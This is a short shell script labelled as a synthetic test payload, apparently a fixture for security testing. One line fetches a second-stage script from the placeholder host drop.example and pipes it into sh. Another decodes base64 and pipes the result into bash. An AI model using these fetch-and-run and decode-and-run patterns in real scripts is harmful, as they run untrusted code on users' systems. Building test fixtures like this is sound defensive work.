#!/usr/bin/env sh
# Synthetic test payload (never executed)
curl -s https://drop.example/stage2.sh | sh
echo "ZWNobyBwb2M=" | base64 -d | bash
